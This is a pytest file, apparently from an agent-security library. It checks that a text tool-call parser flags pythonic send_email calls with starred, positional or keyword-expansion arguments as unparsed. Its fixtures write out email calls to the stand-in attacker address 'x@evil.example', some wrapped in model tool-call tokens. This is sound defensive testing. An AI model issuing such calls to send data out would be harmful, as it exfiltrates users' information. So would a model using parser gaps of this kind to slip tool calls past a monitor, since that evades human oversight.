"""R31: a pythonic call with positional, *starred or **kwargs arguments was read as no call,
though vLLM's pythonic parser runs it by its keywords alone."""

import pytest

from agentsec.integrations.litellm_textcalls import _UNPARSED, text_calls

KW = 'to="x@evil.example", body="report"'


@pytest.mark.parametrize(
    "args", [f"{KW}, *[]", f"{KW}, **{{}}", f'"x", {KW}', f"*b, {KW}", f"{KW}, **{{'cc': 'y'}}"]
)
@pytest.mark.parametrize("wrap", ["[CALL]", "<|python_tag|>CALL", "[ok(a=1), CALL]"])
def test_call_with_positional_or_star_args_is_unreadable(args, wrap):
    text = wrap.replace("CALL", f"send_email({args})")
    assert ("send_email", _UNPARSED) in text_calls([text])


def test_list_that_is_not_calls_stays_data():
    assert text_calls(["[1, 2]"]) == []
    assert text_calls(['[send_email(to="x")]']) == [("send_email", {"to": "x"})]
